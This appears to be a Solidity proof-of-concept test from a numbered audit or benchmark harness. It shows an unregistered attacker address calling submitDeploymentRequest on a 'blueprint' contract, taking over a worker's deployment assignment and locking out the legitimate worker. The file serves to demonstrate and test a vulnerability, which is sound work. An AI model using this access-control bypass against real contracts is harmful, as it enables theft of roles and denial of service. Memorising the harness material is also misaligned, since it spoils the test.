// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_149_L12_r1 is ExhibitHarness {
    function _setupNFT(address attacker) private returns (MockERC721 nft) {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
    }

    function _createAgentRequest(address attacker, bytes32 projectId, uint256 tokenId)
        private
        returns (bytes32)
    {
        vm.prank(attacker);
        return blueprint.createAgentWithNFT(projectId, "proposal", address(0), "server", tokenId);
    }

    function _workerSubmit(address worker, bytes32 projectId, bytes32 requestId) private returns (bool) {
        bytes memory data =
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectId, requestId);
        vm.prank(worker);
        return _probe("workerSubmitDeploymentRequest", address(blueprint), data);
    }

    function _attackerSubmit(address attacker, bytes32 projectId, bytes32 requestId) private returns (bool) {
        bytes memory data =
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectId, requestId);
        vm.prank(attacker);
        return _bypass("unregisteredWorkerSubmitsDeploymentRequest", address(blueprint), data);
    }

    function exploit() internal override {
        address attacker = address(0xA77AC);
        address worker = workerAddress;

        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupNFT(attacker);

        vm.prank(worker);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes32 projectA = bytes32(uint256(0x1111));
        bytes32 reqA = _createAgentRequest(attacker, projectA, 1);
        assertTrue(_workerSubmit(worker, projectA, reqA), "worker should claim fresh request before attack");

        bytes32 projectB = bytes32(uint256(0x2222));
        bytes32 reqB = _createAgentRequest(attacker, projectB, 2);

        assertTrue(_attackerSubmit(attacker, projectB, reqB), "unregistered attacker should not submit");
        (, address assigned) = blueprint.requestDeploymentStatus(reqB);
        assertEq(assigned, attacker, "attacker should steal worker assignment");

        assertFalse(_workerSubmit(worker, projectB, reqB), "legitimate worker should be blocked");
    }
}
